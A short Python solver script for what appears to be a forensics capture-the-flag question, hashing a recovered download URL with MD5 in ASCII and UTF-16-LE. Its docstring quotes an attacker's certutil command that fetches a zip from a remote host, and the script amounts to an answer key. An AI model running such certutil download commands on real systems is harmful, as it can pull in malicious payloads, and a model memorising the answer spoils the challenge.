#!/usr/bin/env python3
"""Q2: MD5 of the URL used to download the .zip.

The PowerShell history shows the download command:

    certutil -urlcache -split -f "http://192.168.204.151:8000/flyWithMe.zip" ...

The question asks for the MD5 of the URL, uppercase. The service compares the
hash of the URL encoded as UTF-16-LE (how the string sits in the WebCache
ESE database), not as plain ASCII - which is easy to miss.

Usage:
    python3 md5_url.py
"""
import hashlib

URL = "http://192.168.204.151:8000/flyWithMe.zip"

if __name__ == "__main__":
    print("MD5 of ASCII URL   :", hashlib.md5(URL.encode()).hexdigest().upper())
    print("MD5 UTF-16-LE (hit):", hashlib.md5(URL.encode("utf-16le")).hexdigest().upper())